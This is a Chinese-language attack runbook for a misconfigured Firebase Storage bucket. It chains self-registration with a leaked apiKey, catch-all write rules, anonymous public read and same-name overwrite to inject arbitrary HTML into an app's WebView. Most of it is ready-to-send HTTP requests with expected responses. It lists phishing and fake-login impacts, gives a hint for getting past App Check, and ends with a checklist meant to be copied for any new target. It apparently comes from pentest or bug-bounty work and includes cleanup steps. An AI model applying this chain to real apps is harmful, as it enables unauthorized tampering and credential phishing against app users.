# Firebase Storage 生产桶：自注册即写 + 匿名公读 + 同名覆盖 → APP WebView 页面注入

## 0. 定性一句话
`<project>.appspot.com` 这个 Firebase Storage 桶的规则是 catch-all（任意前缀可读写），写权限门槛只有「任意已认证 Firebase 用户」；
而该项目的客户端 apiKey 随 APK 公开分发，`accounts:signUp` 未被 App Check / 邮箱验证拦截。
⇒ 零目标账号的第三方自助注册即取得生产桶写权限；桶又允许匿名公读且 APP 内 WebView 直读桶内 HTML ⇒ 同名覆盖 = 向官方 APP 注入页面。

## 1. 前置条件
- 客户端 key：APK `strings` 出 `AIza...`（或前端 bundle / `/session/authconfig` 类接口）。
- 确认 key 归属：`GET https://identitytoolkit.googleapis.com/v1/projects?key=<K>` → 200 得 projectId / projectNumber。
- 出网直连 Google：python `requests(..., trust_env=False)`；curl 加 `--noproxy '*'`（走代理常被改写回包/超时，误判成阴性）。
- 不需要目标站账号、Cookie、设备指纹；只需能上网。

## 2. 拿身份（无 App Check / 无邮箱验证）
```http
POST https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=<K>
Content-Type: application/json

{"email":"probe-<ts>@example.com","password":"<强口令>","returnSecureToken":true}
```
判据：200 + `{"idToken":"eyJ...","localId":"..."}`。
失败形态：`ADMIN_ONLY_OPERATION` = 注册关闭；`App attestation failed` / 400 缺 App Check token = 需先过 attestation（本链在此断，改走 WebView 真实浏览器取 token 的路子）。

## 3. 写对象（判「任意前缀可写」）
```http
POST https://firebasestorage.googleapis.com/v0/b/<BUCKET>/o?uploadType=media&name=artex-vd-probe.html
Authorization: Bearer <idToken>
Content-Type: text/html

<html><body><h1>ARTEX-WRITE-PROOF-1</h1></body></html>
```
判据：200，响应含
`{"name":"artex-vd-probe.html","bucket":"<BUCKET>","generation":"...","contentType":"text/html"}`
`name` 用嵌套前缀（如 `serbia/artex-nested-probe.txt`）再打一次 → 仍 200 即为 catch-all（不是只开了某个固定目录）。

## 4. 匿名回读（判「对象公读」）
```http
GET https://firebasestorage.googleapis.com/v0/b/<BUCKET>/o/artex-vd-probe.html?alt=media
（不带任何头 / Cookie / Authorization）
```
判据：200 + `content-type: text/html` + 正文就是 PROOF-1 原文（未转义、未包 wrapper）。

## 5. 同名覆盖（判「既有对象可替换」）
对同一个 `name` 再发一次 §3，body 改成 `ARTEX-WRITE-PROOF-2` → 200；随后 §4 匿名 GET 返回 PROOF-2 即覆盖成立。
注意：幂等探测用**自建唯一文件名**（先传 A 再传 B），不要拿生产对象当靶。

## 6. 阴性对照（区分「公开写」与「已认证可写」）
不带 `Authorization` 发同一个上传：
```http
POST https://firebasestorage.googleapis.com/v0/b/<BUCKET>/o?uploadType=media&name=artex-vd-probe2.html
Content-Type: text/html

x
```
判据：403 `{"error":{"code":403,"message":"Permission denied."}}`
→ 说明门槛是「任意已认证用户」而不是完全公开；这一条很重要，定级与后续利用路径都靠它。

## 7. 影响面：这些对象是不是 APP 里被直读的
`GET /o/terms.html?alt=media`、`/o/cookie_policy.html?alt=media`（零认证）→ 200 及正常体积。
再在 APK 里 `strings | grep appspot.com`：若出现
`https://firebasestorage.googleapis.com/v0/b/<BUCKET>/o/terms.html?alt=media&token=<uuid>`
这类硬编码 URL，且由 WebView 加载 ⇒ 覆盖该对象即向 APP 用户展示任意 HTML：
- 品牌页面篡改 / 假登录框（凭据钓鱼）
- 假公告/假条款（社工、诱导充值）
- 若 WebView 开了 JS bridge，还能进一步打原生接口

## 8. 清理与复原
```http
DELETE https://firebasestorage.googleapis.com/v0/b/<BUCKET>/o/<name>
Authorization: Bearer <idToken>
```
→ 204。
探针账号：`POST https://identitytoolkit.googleapis.com/v1/accounts:delete?key=<K>` body `{"idToken":"<idToken>"}` → 200。
**复原**：一旦生产对象被覆盖，先找同族/同版本 APP 包里的同名资产（如 `assets/registration_terms.html`）按相同字节数恢复，恢复后匿名 GET 复核 `200 + 原体积`。
（若 `ifGenerationMatch=0` 在服务端被忽略，同名写不会报 412 而是直接覆盖——探测前务必确认这一点，否则会误伤生产对象。）

## 9. 失败常见原因
| 现象 | 原因 |
|---|---|
| signUp 400 `ADMIN_ONLY_OPERATION` | 该项目关闭自助注册，此链断；改从其它泄露面找已认证凭据 |
| signUp 400 `App attestation failed` / 缺 token | 项目开了 App Check，需真实浏览器 CDP 抓 reCAPTCHA Enterprise token |
| 上传 403 `Permission denied.` 且带 Bearer 也 403 | Storage 规则不是 catch-all（按 uid/自定义 claim 限制），需继续找特权身份 |
| 上传 200 但匿名 GET 403 | 对象 private（规则 read 受限），只能写不能读 → 影响降级为存储投毒/占用 |
| 上传 404 / bucket not found | 桶名错（`<projectId>.appspot.com` 或 `<projectId>.firebasestorage.app` 两种命名） |
| 全部请求超时/回包被改写 | 本机系统代理干扰，`--noproxy '*'` / `trust_env=False` |

## 10. 通用化检查清单（换目标照抄）
1. 任意来源拿到 `AIza...` + projectId。
2. `projects?key=` 定项目（无损）。
3. `accounts:signUp` 是否开放（决定有没有身份）。
4. 该身份对 `<project>.appspot.com` 是否可写（`uploadType=media`）。
5. 是否 catch-all（换嵌套前缀再试）。
6. 对象是否匿名公读（`?alt=media` 零头）。
7. 是否可同名覆盖（唯一名 A→B 探测）。
8. 桶内对象是否被前端/APP 直读（grep bundle / strings APK 找 `appspot.com` + `alt=media`）。
9. 无 token 对照是否 403（区分公开写）。
10. 全部收口后清理对象与账号，被覆盖的恢复。